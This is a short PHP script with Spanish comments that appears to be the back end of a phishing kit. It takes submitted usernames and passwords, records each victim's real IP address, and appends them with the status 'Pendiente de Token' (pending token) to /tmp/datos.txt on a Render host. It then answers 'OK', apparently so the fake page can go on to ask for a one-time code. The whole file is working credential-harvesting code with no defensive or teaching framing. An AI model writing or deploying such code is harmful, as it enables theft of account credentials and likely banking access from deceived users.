<?php
session_start();
ini_set('display_errors', 1);
error_reporting(E_ALL);

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $usuario = isset($_POST['usr']) ? $_POST['usr'] : 'No capturado';
    $clave = isset($_POST['pwd']) ? $_POST['pwd'] : 'No capturado';

    // Capturar la IP real
    $ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
    if (strpos($ip_cliente, ',') !== false) {
        $ip_parts = explode(',', $ip_cliente);
        $ip_cliente = trim($ip_parts[0]);
    }

    // Crear el texto que se va a guardar
    $registro = "Fecha: " . date("Y-m-d H:i:s") . " | IP: " . $ip_cliente . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Estado: Pendiente de Token\n";

    // Guardar obligatoriamente en /tmp/datos.txt (porque Render sí deja ahí)
    $ruta = "/tmp/datos.txt";
    
    if (!file_exists($ruta)) {
        @file_put_contents($ruta, "");
    }
    
    @file_put_contents($ruta, $registro, FILE_APPEND);

    echo "OK";
    exit();
}
?>
